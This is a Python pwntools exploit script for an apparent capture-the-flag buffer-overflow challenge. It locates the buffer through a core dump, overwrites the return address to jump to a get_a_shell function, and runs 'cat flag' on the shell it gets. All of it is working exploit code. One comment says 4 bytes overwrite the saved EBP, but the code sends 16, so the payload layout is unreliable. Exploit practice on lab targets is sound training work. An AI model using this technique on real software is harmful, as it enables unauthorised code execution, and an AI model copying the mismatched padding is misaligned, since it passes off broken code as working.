from pwn import *

DEBUG = False # flag to swap between development mode and final execution

elf = ELF("./bof-level00")

# crash the program!
io = elf.process(env={}, setuid=False) # setuid False is necessary to dump a core file
crashing_payload = cyclic(128)
io.sendline(crashing_payload)
io.wait() # wait for the program to terminal
core = io.corefile
buffer_address = core.stack.find(crashing_payload) # find the payload on the stack in the core dump

if DEBUG:
  context.terminal = ["tmux", "splitw", "-h"]
  context.log_level = "DEBUG"
  io = elf.debug(env={})
else:
  io = elf.process(env={})

# exploit the program!

# 24 bytes of padding, followed by "abcd" (0x64636261) and "efgh" (0x68676665) to overwrite,
# then 4 more bytes to overwrite the saved EBP, and finally the address of get_a_shell to overwrite

addr_get_a_shell = p32(elf.symbols['get_a_shell'])

buf = io.recvline()
io.sendline(24 * b"A" + b"abcd" + b"efgh" + 4*b"BBBB"+ addr_get_a_shell)


# get the flag
# io.interactive()

sleep(0.5)

io.sendline(b"cat flag")
import re
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
